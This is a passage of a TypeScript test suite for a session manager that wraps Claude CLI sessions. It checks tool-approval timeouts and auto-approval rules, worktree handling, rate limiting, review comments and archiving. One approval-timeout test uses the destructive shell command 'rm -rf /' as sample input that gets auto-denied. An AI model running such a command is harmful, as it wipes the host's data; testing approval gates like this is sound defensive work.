      mockPrepareWorktree.mockReturnValue(new Promise(r => { finish = r }))
      const ws = fakeWs()
      sm.join(s.id, ws)

      const preparing = sm.prepareSessionWorktree(s.id, '/repos/myproject')
      sm.sendInput(s.id, 'first message')
      expect(s._heldInputs).toEqual(['first message'])
      // Still preparing: no "worktree unavailable" error.
      expect(ws.send.mock.calls.map((c: any) => JSON.parse(c[0])).filter((m: any) => m.subtype === 'error')).toHaveLength(0)

      finish({ ...created('/repos/myproject-wt-1'), baseRef: 'origin/main' })
      const result = await preparing
      const sendSpy = vi.spyOn(sm, 'sendInput').mockImplementation(() => {})
      const startSpy = vi.spyOn(sm, 'startClaude').mockReturnValue(true)
      sm.startPreparedSession(s.id, result as any)

      expect(sendSpy).toHaveBeenCalledWith(s.id, 'first message')
      expect(startSpy).not.toHaveBeenCalled()
      expect(s._heldInputs).toBeUndefined()
      const notices = ws.send.mock.calls.map((c: any) => JSON.parse(c[0])).filter((m: any) => m.subtype === 'notification')
      expect(notices.at(-1).text).toBe('Worktree ready: /repos/myproject-wt-1 (branched from origin/main)')
    })

    it('starts a prepared session with nothing held right away', async () => {
      const s = sm.create('iso-empty', '/repos/myproject', { useWorktree: true })
      mockPrepareWorktree.mockResolvedValue(created('/repos/myproject-wt-2'))
      const result = await sm.prepareSessionWorktree(s.id, '/repos/myproject')
      const startSpy = vi.spyOn(sm, 'startClaude').mockReturnValue(true)

      sm.startPreparedSession(s.id, result as any)

      expect(startSpy).toHaveBeenCalledWith(s.id)
    })

    it('switches to the shared checkout only on explicit request', () => {
      const s = sm.create('iso-switch', '/repos/myproject-wt-1', { useWorktree: true, groupDir: '/repos/myproject' })
      s.worktreePath = '/repos/myproject-wt-1'
      s.worktreeState = 'missing'
      const startSpy = vi.spyOn(sm, 'startClaude').mockReturnValue(true)

      expect(sm.useExistingCheckout(s.id)).toBe(true)

      expect(s.executionMode).toBe('existing-checkout')
      expect(s.workingDir).toBe('/repos/myproject')
      expect(s.worktreePath).toBeUndefined()
      expect(s.worktreeState).toBeUndefined()
      expect(startSpy).toHaveBeenCalledWith(s.id)
    })

    it('refuses to switch while a worktree is being prepared', () => {
      const s = sm.create('iso-busy', '/repos/myproject', { useWorktree: true })

      expect(sm.useExistingCheckout(s.id)).toBe(false)
      expect(s.executionMode).toBe('isolated')
    })
  })

  describe('client lifecycle: join/leave grace timer', () => {
    it('join re-broadcasts pending tool approval prompts', () => {
      const s = sm.create('rejoin-test', '/tmp')
      const promptMsg = { type: 'prompt', promptType: 'permission', question: 'Allow Bash?', toolName: 'Bash', requestId: 'r1' }
      s.pendingToolApprovals.set('r1', {
        resolve: vi.fn(),
        toolName: 'Bash',
        toolInput: { command: 'ls' },
        requestId: 'r1',
        promptMsg: promptMsg as any,
      })

      const ws = fakeWs()
      sm.join(s.id, ws)

      // The pending prompt should have been re-broadcast to the joining client
      expect(ws.send).toHaveBeenCalled()
      const sent = JSON.parse(ws.send.mock.calls[0][0])
      expect(sent.type).toBe('prompt')
      expect(sent.toolName).toBe('Bash')
    })

    it('join re-broadcasts pending control request prompts', () => {
      const s = sm.create('rejoin-ctrl', '/tmp')
      const promptMsg = { type: 'prompt', promptType: 'permission', question: 'Allow Write?', toolName: 'Write', requestId: 'c1' }
      s.pendingControlRequests.set('c1', {
        requestId: 'c1',
        toolName: 'Write',
        toolInput: { file_path: '/tmp/x' },
        promptMsg: promptMsg as any,
      })

      const ws = fakeWs()
      sm.join(s.id, ws)

      expect(ws.send).toHaveBeenCalled()
      const sent = JSON.parse(ws.send.mock.calls[0][0])
      expect(sent.type).toBe('prompt')
      expect(sent.toolName).toBe('Write')
    })

    it('join cancels leave grace timer', () => {
      vi.useFakeTimers()
      const s = sm.create('grace-cancel', '/tmp', { source: 'workflow' })
      const ws1 = fakeWs()
      sm.join(s.id, ws1)

      const resolve = vi.fn()
      s.pendingToolApprovals.set('r1', { resolve, toolName: 'Bash', toolInput: { command: 'ls' }, requestId: 'r1' })

      // Last client leaves — starts grace timer
      sm.leave(s.id, ws1)
      expect(s._leaveGraceTimer).not.toBeNull()

      // New client joins before grace period expires — timer should be cancelled
      const ws2 = fakeWs()
      sm.join(s.id, ws2)
      expect(s._leaveGraceTimer).toBeNull()

      // Advance past the grace period — should NOT auto-deny since timer was cancelled
      vi.advanceTimersByTime(5000)
      expect(resolve).not.toHaveBeenCalled()
      expect(s.pendingToolApprovals.size).toBe(1)

      vi.useRealTimers()
    })

    it('leave starts grace timer only when last client leaves', () => {
      vi.useFakeTimers()
      const s = sm.create('grace-multi', '/tmp', { source: 'workflow' })
      const ws1 = fakeWs()
      const ws2 = fakeWs()
      sm.join(s.id, ws1)
      sm.join(s.id, ws2)

      // Remove first client — not the last, so no grace timer started
      sm.leave(s.id, ws1)
      expect(s._leaveGraceTimer).toBeNull()
      expect(s.clients.size).toBe(1)

      // Remove last client — grace timer should start
      sm.leave(s.id, ws2)
      expect(s._leaveGraceTimer).not.toBeNull()
      expect(s.clients.size).toBe(0)

      vi.useRealTimers()
    })
  })

  describe('tool approval timeout (300s)', () => {
    beforeEach(() => {
      vi.useFakeTimers()
    })

    afterEach(() => {
      vi.useRealTimers()
    })

    it('auto-denies tool approval after 300 seconds for interactive sessions', async () => {
      const s = sm.create('timeout-test', '/tmp')
      const ws = fakeWs()
      sm.join(s.id, ws)

      const approvalPromise = sm.requestToolApproval(s.id, 'Bash', { command: 'rm -rf /' })

      expect(s.pendingToolApprovals.size).toBe(1)

      // Advance 299 seconds — not timed out yet
      vi.advanceTimersByTime(299_000)
      expect(s.pendingToolApprovals.size).toBe(1)

      // Advance past 300 seconds — should auto-deny
      vi.advanceTimersByTime(2_000)

      const result = await approvalPromise
      expect(result).toEqual({ allow: false, always: false })
      expect(s.pendingToolApprovals.size).toBe(0)

      // Should have sent prompt_dismiss to clients
      const dismissMsgs = ws.send.mock.calls
        .map((c: any) => JSON.parse(c[0]))
        .filter((m: any) => m.type === 'prompt_dismiss')
      expect(dismissMsgs.length).toBeGreaterThanOrEqual(1)
    })

    it('a timeout while the phone was away is told to it when it comes back', async () => {
      const s = sm.create('timeout-away', '/tmp')
      const phone = fakeWs()
      sm.join(s.id, phone)
      const approvalPromise = sm.requestToolApproval(s.id, 'Bash', { command: 'ls' })
      sm.leave(s.id, phone)

      vi.advanceTimersByTime(301_000)
      expect(await approvalPromise).toEqual({ allow: false, always: false })

      const back = fakeWs()
      sm.join(s.id, back)
      const errors = back.send.mock.calls.map((c: any) => JSON.parse(c[0])).filter((m: any) => m.type === 'error')
      expect(errors).toHaveLength(1)
      expect(errors[0].message).toMatch(/^While you were away: Approval request for Bash timed out/)
    })

    it('agent sessions also time out at 5 minutes (same as all approval types)', async () => {
      const s = sm.create('agent-timeout', '/tmp')
      s.source = 'agent'
      const ws = fakeWs()
      sm.join(s.id, ws)

      const approvalPromise = sm.requestToolApproval(s.id, 'Bash', { command: 'ls' })

      expect(s.pendingToolApprovals.size).toBe(1)

      // Advance 299 seconds — should NOT time out yet
      vi.advanceTimersByTime(299_000)
      expect(s.pendingToolApprovals.size).toBe(1)

      // Advance past 300 seconds — should time out
      vi.advanceTimersByTime(2_000)

      const result = await approvalPromise
      expect(result).toEqual({ allow: false, always: false })
      expect(s.pendingToolApprovals.size).toBe(0)
    })

    it('uses 5-minute timeout for AskUserQuestion', async () => {
      const s = sm.create('question-timeout', '/tmp')
      const ws = fakeWs()
      sm.join(s.id, ws)

      const approvalPromise = sm.requestToolApproval(s.id, 'AskUserQuestion', {
        questions: [{ question: 'Pick a color' }],
      })

      expect(s.pendingToolApprovals.size).toBe(1)

      // Advance 60 seconds — should NOT time out for questions
      vi.advanceTimersByTime(60_000)
      expect(s.pendingToolApprovals.size).toBe(1)

      // Advance to 5 minutes — should time out
      vi.advanceTimersByTime(240_000)

      const result = await approvalPromise
      expect(result).toEqual({ allow: false, always: false })
      expect(s.pendingToolApprovals.size).toBe(0)
    })

    it('clears timeout when approval is resolved before timeout', async () => {
      const s = sm.create('early-resolve', '/tmp')
      const ws = fakeWs()
      sm.join(s.id, ws)

      const approvalPromise = sm.requestToolApproval(s.id, 'Bash', { command: 'echo hi' })

      expect(s.pendingToolApprovals.size).toBe(1)

      // Resolve the approval before timeout
      const pending = s.pendingToolApprovals.values().next().value!
      pending.resolve({ allow: true, always: false })

      const result = await approvalPromise
      expect(result).toEqual({ allow: true, always: false })

      // Advance past timeout — should not cause issues (timer was cleared)
      vi.advanceTimersByTime(70_000)
      // No error, no double-resolve
    })
  })

  describe('resolveAutoApproval() via allowedTools', () => {
    it('auto-approves when tool matches session allowedTools (simple name)', async () => {
      const s = sm.create('allowed-tools', '/tmp', { allowedTools: ['WebFetch', 'Read'] })

      const result = await sm.requestToolApproval(s.id, 'WebFetch', {})
      expect(result).toEqual({ allow: true, always: false })
      expect(s.pendingToolApprovals.size).toBe(0)
    })

    it('auto-approves Bash with parameterized pattern in allowedTools', async () => {
      const s = sm.create('bash-pattern', '/tmp', { allowedTools: ['Bash(curl:*)'] })

      const result = await sm.requestToolApproval(s.id, 'Bash', { command: 'curl https://example.com' })
      expect(result).toEqual({ allow: true, always: false })
      expect(s.pendingToolApprovals.size).toBe(0)
    })

    it('does not auto-approve Bash when command does not match pattern', async () => {
      const s = sm.create('bash-no-match', '/tmp', { allowedTools: ['Bash(curl:*)'] })
      const ws = fakeWs()
      sm.join(s.id, ws)

      const promise = sm.requestToolApproval(s.id, 'Bash', { command: 'wget https://example.com' })

      // Should prompt — not auto-approved
      expect(s.pendingToolApprovals.size).toBe(1)

      // Resolve to avoid leaked promise
      s.pendingToolApprovals.values().next().value!.resolve({ allow: false, always: false })
      await promise
    })

    it('does not auto-approve tool not in allowedTools list', async () => {
      const s = sm.create('not-allowed', '/tmp', { allowedTools: ['Read'] })
      const ws = fakeWs()
      sm.join(s.id, ws)

      const promise = sm.requestToolApproval(s.id, 'Write', { file_path: '/tmp/x' })

      expect(s.pendingToolApprovals.size).toBe(1)

      s.pendingToolApprovals.values().next().value!.resolve({ allow: false, always: false })
      await promise
    })

    it('auto-approves Bash with exact prefix match in allowedTools', async () => {
      const s = sm.create('bash-exact', '/tmp', { allowedTools: ['Bash(git:*)'] })

      const result = await sm.requestToolApproval(s.id, 'Bash', { command: 'git status' })
      expect(result).toEqual({ allow: true, always: false })
    })

    it('does not match parameterized pattern for wrong tool name', async () => {
      const s = sm.create('wrong-tool', '/tmp', { allowedTools: ['Bash(curl:*)'] })
      const ws = fakeWs()
      sm.join(s.id, ws)

      const promise = sm.requestToolApproval(s.id, 'Write', { command: 'curl something' })

      expect(s.pendingToolApprovals.size).toBe(1)

      s.pendingToolApprovals.values().next().value!.resolve({ allow: false, always: false })
      await promise
    })
  })

  describe('resolveAutoApproval() via permissionMode', () => {
    it('auto-approves file tools when permissionMode is acceptEdits', async () => {
      const s = sm.create('perm-edits', '/tmp', { permissionMode: 'acceptEdits' })

      for (const tool of ['Write', 'Edit', 'Read', 'Glob', 'Grep', 'NotebookEdit']) {
        const result = await sm.requestToolApproval(s.id, tool, { file_path: '/tmp/x' })
        expect(result).toEqual({ allow: true, always: false })
      }
      expect(s.pendingToolApprovals.size).toBe(0)
    })

    it('auto-approves file tools when permissionMode is bypassPermissions', async () => {
      const s = sm.create('perm-bypass', '/tmp', { permissionMode: 'bypassPermissions' })

      const result = await sm.requestToolApproval(s.id, 'Write', { file_path: '/tmp/x' })
      expect(result).toEqual({ allow: true, always: false })
    })

    it('does not auto-approve file tools when permissionMode is default', async () => {
      const s = sm.create('perm-default', '/tmp', { permissionMode: 'default' })
      const ws = fakeWs()
      sm.join(s.id, ws)

      const promise = sm.requestToolApproval(s.id, 'Write', { file_path: '/tmp/x' })
      expect(s.pendingToolApprovals.size).toBe(1)

      s.pendingToolApprovals.values().next().value!.resolve({ allow: false, always: false })
      await promise
    })

    it('does not auto-approve non-file tools via permissionMode', async () => {
      const s = sm.create('perm-bash', '/tmp', { permissionMode: 'acceptEdits' })
      const ws = fakeWs()
      sm.join(s.id, ws)

      const promise = sm.requestToolApproval(s.id, 'Bash', { command: 'ls' })
      expect(s.pendingToolApprovals.size).toBe(1)

      s.pendingToolApprovals.values().next().value!.resolve({ allow: false, always: false })
      await promise
    })
  })

  describe('handleClaudeExit — spawn failure preservation', () => {
    it('preserves claudeSessionId when spawn failed (ENOENT)', () => {
      vi.useFakeTimers()
      const s = sm.create('spawn-fail-test', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any).claudeSessionId = 'my-claude-session'
      ;(session as any).restartCount = 0

      const cp = fakeClaudeProcess(false)
      cp.hadOutput.mockReturnValue(false)
      cp.hasSpawnFailed.mockReturnValue(true)

      ;(sm as any).handleClaudeExit(cp, session, s.id, 1, null)

      // claudeSessionId should be preserved (not cleared) because spawn failed
      expect(session.claudeSessionId).toBe('my-claude-session')
      vi.useRealTimers()
    })

    it('clears claudeSessionId after consecutive no-output exits reach threshold', () => {
      vi.useFakeTimers()
      const s = sm.create('no-output-test', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any).claudeSessionId = 'stale-session'
      ;(session as any).restartCount = 0
      ;(session as any)._noOutputExitCount = 0

      const cp1 = fakeClaudeProcess(false)
      cp1.hadOutput.mockReturnValue(false)
      cp1.hasSpawnFailed.mockReturnValue(false)

      // First no-output exit: should preserve claudeSessionId (threshold=2)
      ;(sm as any).handleClaudeExit(cp1, session, s.id, 1, null)
      expect(session.claudeSessionId).toBe('stale-session')
      expect((session as any)._noOutputExitCount).toBe(1)

      // Second no-output exit: should clear claudeSessionId
      session.claudeProcess = null // reset for second exit
      const cp2 = fakeClaudeProcess(false)
      cp2.hadOutput.mockReturnValue(false)
      cp2.hasSpawnFailed.mockReturnValue(false)
      ;(sm as any).handleClaudeExit(cp2, session, s.id, 1, null)
      expect(session.claudeSessionId).toBeNull()
      expect((session as any)._noOutputExitCount).toBe(0)

      vi.useRealTimers()
    })

    // The CLI prints "No conversation found" to stderr but still writes a
    // result event to stdout, so hadOutput() is true and the no-output
    // heuristic never fires. Every retry then resumes the same dead ID.
    it('clears claudeSessionId on the first "no conversation found" exit, despite output', () => {
      vi.useFakeTimers()
      const s = sm.create('resume-gone-test', '/tmp')
      const session = sm.get(s.id)!
      ;(session as any).claudeSessionId = 'deleted-transcript'
      ;(session as any).restartCount = 0

      const cp = fakeClaudeProcess(false)
      cp.hadOutput.mockReturnValue(true)
      cp.hasSpawnFailed.mockReturnValue(false)
      cp.hasResumeNotFound.mockReturnValue(true)

      ;(sm as any).handleClaudeExit(cp, session, s.id, 1, null)

      expect(session.claudeSessionId).toBeNull()
      vi.useRealTimers()
    })
  })

  describe('handleClaudeExit — missing workingDir fallback', () => {
    it('keeps a worktree session on its worktree instead of falling back to groupDir', () => {
      vi.useFakeTimers()
      const mockedExistsSync = vi.mocked(existsSync)
      const s = sm.create('wt-deleted', '/repos/project-wt-abc12345')
      const session = sm.get(s.id)!
      ;(session as any).groupDir = '/repos/project'
      ;(session as any).worktreePath = '/repos/project-wt-abc12345'
      ;(session as any).restartCount = 0

      mockedExistsSync.mockImplementation((p) => {
        const ps = String(p)
        if (ps.startsWith('/repos/project-wt-abc12345')) return false
        if (ps.includes('sessions.json')) return false
        return true
      })

      const ws = fakeWs()
      sm.join(s.id, ws)

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 1, null)

      expect(session.workingDir).toBe('/repos/project-wt-abc12345')
      expect(session.worktreePath).toBe('/repos/project-wt-abc12345')
      expect(session.worktreeState).toBe('missing')
      const messages = ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))
      expect(messages.some((m: any) => m.type === 'system_message' && m.subtype === 'error' && m.text?.includes('isolated'))).toBe(true)
      expect(messages.some((m: any) => m.type === 'exit')).toBe(true)

      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
      vi.useRealTimers()
    })

    it('stops session when workingDir gone and no fallback groupDir', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const s = sm.create('wt-no-fallback', '/repos/project-wt-abc12345')
      const session = sm.get(s.id)!
      ;(session as any).groupDir = undefined
      ;(session as any).restartCount = 0

      // workingDir doesn't exist, no groupDir
      mockedExistsSync.mockImplementation((p) => {
        const ps = String(p)
        if (ps === '/repos/project-wt-abc12345') return false
        if (ps.includes('sessions.json')) return false
        return true
      })

      const ws = fakeWs()
      sm.join(s.id, ws)

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 1, null)

      // Should mark as stopped
      expect(session._stoppedByUser).toBe(true)

      // Should broadcast error about no fallback
      const messages = ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))
      const errorMsg = messages.find((m: any) =>
        m.type === 'system_message' && m.subtype === 'error' && m.text?.includes('no fallback')
      )
      expect(errorMsg).toBeDefined()

      // Reset mock
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
    })

    it('stops session when both workingDir and groupDir are gone', () => {
      const mockedExistsSync = vi.mocked(existsSync)
      const s = sm.create('wt-both-gone', '/repos/project-wt-abc12345')
      const session = sm.get(s.id)!
      ;(session as any).groupDir = '/repos/also-gone'
      ;(session as any).restartCount = 0

      mockedExistsSync.mockImplementation((p) => {
        const ps = String(p)
        if (ps === '/repos/project-wt-abc12345') return false
        if (ps === '/repos/also-gone') return false
        if (ps.includes('sessions.json')) return false
        return true
      })

      const ws = fakeWs()
      sm.join(s.id, ws)

      ;(sm as any).handleClaudeExit(fakeClaudeProcess(false), session, s.id, 1, null)

      expect(session._stoppedByUser).toBe(true)

      // Reset mock
      mockedExistsSync.mockImplementation((p) => String(p).includes('sessions.json') ? false : true)
    })
  })

  describe('discardChanges', () => {
    it('returns diff_error when session not found', async () => {
      const sm = new SessionManager()
      const result = await sm.discardChanges('nonexistent-session', 'all')
      expect(result).toEqual({ type: 'diff_error', message: 'Session not found' })
    })

    it('delegates to diffManager.discardChanges with session workingDir and all params', async () => {
      const sm = new SessionManager()
      const s = sm.create('test-session', '/tmp/test-repo')
      const diffManager = (sm as any).diffManager
      const mockResult = { type: 'discard_result' as const }
      const spy = vi.spyOn(diffManager, 'discardChanges').mockResolvedValue(mockResult)
      const paths = ['file1.ts', 'file2.ts']
      const statuses: Record<string, string> = { 'file1.ts': 'modified', 'file2.ts': 'added' }

      const result = await sm.discardChanges(s.id, 'staged', paths, statuses as any)

      expect(spy).toHaveBeenCalledWith('/tmp/test-repo', 'staged', paths, statuses)
      expect(result).toEqual(mockResult)
    })
  })

  describe('rate-limit circuit breaker', () => {
    it('isRateLimited returns false initially', () => {
      expect(sm.isRateLimited()).toBe(false)
    })

    it('engages cooldown when onRateLimitEvent fires', () => {
      const s = sm.create('test', '/tmp')
      ;(sm as any).onRateLimitEvent(s, s.id, { type: 'rate_limit_event', overageStatus: 'rejected' })
      expect(sm.isRateLimited()).toBe(true)
    })

    it('clears after cooldown elapses', () => {
      vi.useFakeTimers()
      const s = sm.create('test', '/tmp')
      ;(sm as any).onRateLimitEvent(s, s.id, { type: 'rate_limit_event', overageStatus: 'rejected' })
      expect(sm.isRateLimited()).toBe(true)
      // RATE_LIMIT_COOLDOWN_MS is 60 minutes; advance just past it
      vi.advanceTimersByTime(60 * 60 * 1000 + 1)
      expect(sm.isRateLimited()).toBe(false)
      vi.useRealTimers()
    })

    it('broadcasts a notification only on the first hit during a cooldown window', () => {
      const s = sm.create('test', '/tmp')
      const ws = fakeWs()
      sm.join(s.id, ws)

      ;(sm as any).onRateLimitEvent(s, s.id, { type: 'rate_limit_event', overageStatus: 'rejected' })
      const firstCallCount = ws.send.mock.calls.length

      // A second event during the same cooldown should not re-broadcast
      ;(sm as any).onRateLimitEvent(s, s.id, { type: 'rate_limit_event', overageStatus: 'rejected' })
      expect(ws.send.mock.calls.length).toBe(firstCallCount)
    })

    it('does NOT engage on informational rate_limit_event without overageStatus', () => {
      // The Claude CLI emits status-style rate_limit_events around startup
      // and after turns even when the user is well under quota (~8% session,
      // ~14% weekly). Tripping the breaker on these is a false alarm.
      const s = sm.create('test', '/tmp')
      ;(sm as any).onRateLimitEvent(s, s.id, { type: 'rate_limit_event' })
      expect(sm.isRateLimited()).toBe(false)
    })

    it('does NOT engage when overageStatus is anything other than "rejected"', () => {
      const s = sm.create('test', '/tmp')
      ;(sm as any).onRateLimitEvent(s, s.id, { type: 'rate_limit_event', overageStatus: 'warning' })
      expect(sm.isRateLimited()).toBe(false)
      ;(sm as any).onRateLimitEvent(s, s.id, { type: 'rate_limit_event', overageStatus: 'ok' })
      expect(sm.isRateLimited()).toBe(false)
    })
  })

  describe('headless conversation cap', () => {
    it('clears claudeSessionId when a headless session passes the turn cap', () => {
      const s = sm.create('orch', '/tmp', { source: 'orchestrator' })
      s.claudeSessionId = 'long-running-claude-id'
      s._claudeTurnCount = 100 // MAX_HEADLESS_CONVERSATION_TURNS
      ;(s as any).claudeProcess = fakeClaudeProcess(true)

      ;(sm as any).handleClaudeResult(s, s.id, 'success', false)

      expect(s.claudeSessionId).toBeNull()
      expect(s._claudeTurnCount).toBe(0)
    })

    it('leaves interactive sessions untouched at the same turn count', () => {
      const s = sm.create('manual', '/tmp')
      s.claudeSessionId = 'manual-claude-id'
      s._claudeTurnCount = 200
      ;(s as any).claudeProcess = fakeClaudeProcess(true)

      ;(sm as any).handleClaudeResult(s, s.id, 'success', false)

      expect(s.claudeSessionId).toBe('manual-claude-id')
    })

    it('does not clear claudeSessionId for headless sessions below the cap', () => {
      const s = sm.create('orch', '/tmp', { source: 'orchestrator' })
      s.claudeSessionId = 'still-fresh'
      s._claudeTurnCount = 10
      ;(s as any).claudeProcess = fakeClaudeProcess(true)

      ;(sm as any).handleClaudeResult(s, s.id, 'success', false)

      expect(s.claudeSessionId).toBe('still-fresh')
    })
  })

  describe('review comments', () => {
    const owner = { id: 'owner', role: 'owner' as const }
    const alice = { id: 'alice', role: 'grantee' as const }
    const bob = { id: 'bob', role: 'grantee' as const }
    const at = (startLine: number, path = 'app.ts') => ({ path, side: 'new' as const, startLine, endLine: startLine, view: 'branch' as const })

    function sessionWithClient() {
      const s = sm.create('review', '/repos/app')
      const ws = fakeWs()
      sm.join(s.id, ws)
      ws.send.mockClear()
      return { s, ws }
    }
    const sentOf = (ws: any) => ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))

    it('stores drafts with their author and tells every client', async () => {
      const { s, ws } = sessionWithClient()

      expect(await sm.addReviewComment(s.id, at(3), '  Why?  ', alice)).toBeNull()

      const [comment] = s.reviewComments!
      expect(comment).toMatchObject({ body: 'Why?', status: 'draft', author: 'alice', authorRole: 'grantee' })
      expect(mockCreateAnchor).toHaveBeenCalledWith('/repos/app', at(3))
      const broadcast = sentOf(ws).find((m: any) => m.type === 'review_comments')
      expect(broadcast.comments).toHaveLength(1)
      expect(broadcast.comments[0].stale).toBe(false)
    })

    it('rejects empty comments and reports anchor errors', async () => {
      const { s } = sessionWithClient()
      const { createAnchor } = await vi.importActual<typeof import('./review-comments.js')>('./review-comments.js')
      mockCreateAnchor.mockImplementation((cwd: string, input: any) => createAnchor(cwd, input))

      expect(await sm.addReviewComment(s.id, at(1), '   ', owner)).toBe('The comment is empty.')
      expect(await sm.addReviewComment(s.id, { ...at(1), path: '../x' }, 'hi', owner)).toContain('Invalid path')
      expect(s.reviewComments ?? []).toHaveLength(0)
    })

    it('lets only the author or the owner edit and delete', async () => {
      const { s } = sessionWithClient()
      await sm.addReviewComment(s.id, at(1), 'mine', alice)
      const id = s.reviewComments![0].id

      expect(await sm.updateReviewComment(s.id, id, 'hijack', bob)).toContain('Only the author')
      expect(await sm.deleteReviewComment(s.id, id, bob)).toContain('Only the author')
      expect(await sm.updateReviewComment(s.id, id, 'edited', alice)).toBeNull()
      expect(s.reviewComments![0].body).toBe('edited')
      expect(await sm.deleteReviewComment(s.id, id, owner)).toBeNull()
      expect(s.reviewComments).toEqual([])
    })

    it('sends all drafts as one prompt, echoes it, and marks them sent', async () => {
      const { s, ws } = sessionWithClient()
      await sm.addReviewComment(s.id, at(9, 'b.ts'), 'second file', owner)
      await sm.addReviewComment(s.id, at(2), 'first file', alice)
      const input = vi.spyOn(sm, 'sendInput').mockImplementation(() => {})
      ws.send.mockClear()

      expect(await sm.sendReviewFeedback(s.id, {})).toBeNull()

      expect(input).toHaveBeenCalledOnce()
      const prompt = input.mock.calls[0][1]
      expect(prompt).toContain('(2 comments)')
      expect(prompt.indexOf('first file')).toBeLessThan(prompt.indexOf('second file'))
      expect(sentOf(ws).some((m: any) => m.type === 'user_echo' && m.text === prompt)).toBe(true)
      expect(s.reviewComments!.every(c => c.status === 'sent' && c.sentAt)).toBe(true)
      expect(await sm.updateReviewComment(s.id, s.reviewComments![0].id, 'late edit', owner)).toContain('cannot be edited')
      expect(await sm.sendReviewFeedback(s.id, {})).toBe('There are no draft comments to send.')
    })

    it('refuses stale drafts unless explicitly sent with their original code', async () => {
      const { s } = sessionWithClient()
      await sm.addReviewComment(s.id, at(1), 'moved code', owner)
      mockIsAnchorStale.mockResolvedValue(true)
      const input = vi.spyOn(sm, 'sendInput').mockImplementation(() => {})

      expect(await sm.sendReviewFeedback(s.id, {})).toContain('1 comment(s) point at code that has changed')
      expect(input).not.toHaveBeenCalled()
      expect((await sm.listReviewComments(s.id))![0].stale).toBe(true)

      expect(await sm.sendReviewFeedback(s.id, { includeStale: true })).toBeNull()
      expect(input.mock.calls[0][1]).toContain('this code has changed since the comment was written')
    })

    it('sends only the chosen drafts', async () => {
      const { s } = sessionWithClient()
      await sm.addReviewComment(s.id, at(1), 'one', owner)
      await sm.addReviewComment(s.id, at(2), 'two', owner)
      const input = vi.spyOn(sm, 'sendInput').mockImplementation(() => {})

      await sm.sendReviewFeedback(s.id, { ids: [s.reviewComments![1].id] })

      expect(input.mock.calls[0][1]).toContain('(1 comment)')
      expect(s.reviewComments!.map(c => c.status)).toEqual(['draft', 'sent'])
    })

    it('does not send feedback to an archived session', async () => {
      const { s } = sessionWithClient()
      await sm.addReviewComment(s.id, at(1), 'x', owner)
      sm.archiveSession(s.id)

      expect(await sm.sendReviewFeedback(s.id, {})).toContain('archived')
      expect(s.reviewComments![0].status).toBe('draft')
    })
  })

  describe('archive and resume', () => {
    const DAY = 24 * 60 * 60 * 1000

    it('stops the process, hides the session and keeps its worktree', () => {
      const s = sm.create('arch', '/tmp')
      s.worktreePath = '/repos/myproject-wt-1'
      const cp = fakeClaudeProcess()
      s.claudeProcess = cp

      expect(sm.archiveSession(s.id)).toBe(true)

      expect(cp.stop).toHaveBeenCalledOnce()
      expect(s.archivedAt).toBeTruthy()
      expect(s.worktreePath).toBe('/repos/myproject-wt-1')
      expect(mockRemoveWorktree).not.toHaveBeenCalled()
      expect(sm.list().some(i => i.id === s.id)).toBe(false)
      expect(sm.listArchived().map(i => i.id)).toEqual([s.id])
      expect(sm.get(s.id)).toBeDefined()
    })

    it('refuses to archive the orchestrator session', () => {
      const s = sm.create('orch', '/tmp', { source: 'orchestrator' })

      expect(sm.archiveSession(s.id)).toBe(false)
      expect(s.archivedAt).toBeUndefined()
    })

    it('never starts an archived session, even from a pending restart or input', () => {
      const s = sm.create('arch-start', '/tmp')
      sm.archiveSession(s.id)
      const ws = fakeWs()
      sm.join(s.id, ws)
      ws.send.mockClear()

      expect(sm.startClaude(s.id)).toBe(false)
      sm.sendInput(s.id, 'hello')

      expect(s.claudeProcess).toBeNull()
      const msgs = ws.send.mock.calls.map((c: any) => JSON.parse(c[0]))
      expect(msgs.some((m: any) => m.subtype === 'error' && m.text.includes('archived'))).toBe(true)
    })

    it('resumes into the active list without starting a process', () => {
      const s = sm.create('arch-resume', '/tmp')
      sm.archiveSession(s.id)

      expect(sm.resumeSession(s.id)).toBe(true)

      expect(s.archivedAt).toBeUndefined()
      expect(s.claudeProcess).toBeNull()
      expect(sm.list().some(i => i.id === s.id)).toBe(true)
      expect(sm.resumeSession(s.id)).toBe(false)
    })

    it('does not auto-restore an archived session on server start', () => {
      vi.useFakeTimers()
      try {
        const s = sm.create('arch-restore', '/tmp')
        s.claudeSessionId = 'abc'
        s._wasActiveBeforeRestart = true
        s.archivedAt = new Date().toISOString()
        const startSpy = vi.spyOn(sm, 'startClaude')

        sm.restoreActiveSessions()
        vi.advanceTimersByTime(5000)

        expect(startSpy).not.toHaveBeenCalled()
      } finally {
        vi.useRealTimers()
      }
    })

    it('reaper archives a stale session that owns an existing worktree instead of deleting it', () => {
      const s = sm.create('stale-wt', '/tmp')
      s.worktreePath = '/tmp'  // exists on disk
      s.created = new Date(Date.now() - 8 * DAY).toISOString()

      ;(sm as any).reapIdleSessions()

      expect(sm.get(s.id)?.archivedAt).toBeTruthy()
      expect(mockRemoveWorktree).not.toHaveBeenCalled()
    })

    it('reaper still prunes a stale session without a worktree', () => {
      const s = sm.create('stale-plain', '/tmp')
      s.created = new Date(Date.now() - 8 * DAY).toISOString()

      ;(sm as any).reapIdleSessions()

      expect(sm.get(s.id)).toBeUndefined()
    })

    it('reaper never prunes an archived session', () => {
      const s = sm.create('stale-archived', '/tmp')
      s.created = new Date(Date.now() - 90 * DAY).toISOString()
      sm.archiveSession(s.id)

      ;(sm as any).reapIdleSessions()

      expect(sm.get(s.id)).toBeDefined()
    })

    describe('working-file removal', () => {
      function archivedWithWorktree() {
        const s = sm.create('rm', '/repos/myproject-wt-1', { groupDir: '/repos/myproject' })
        s.worktreePath = '/repos/myproject-wt-1'
        s.worktreeBranch = 'wt/x'
        sm.archiveSession(s.id)
        return s
      }

      it('preflight reports dirty and untracked files as blockers', async () => {
        const s = archivedWithWorktree()
        mockInspectWorktree.mockResolvedValue({ exists: true, modified: ['a.ts'], untracked: ['b.txt', 'c.txt'], branch: 'wt/x', uniqueCommits: 3 })

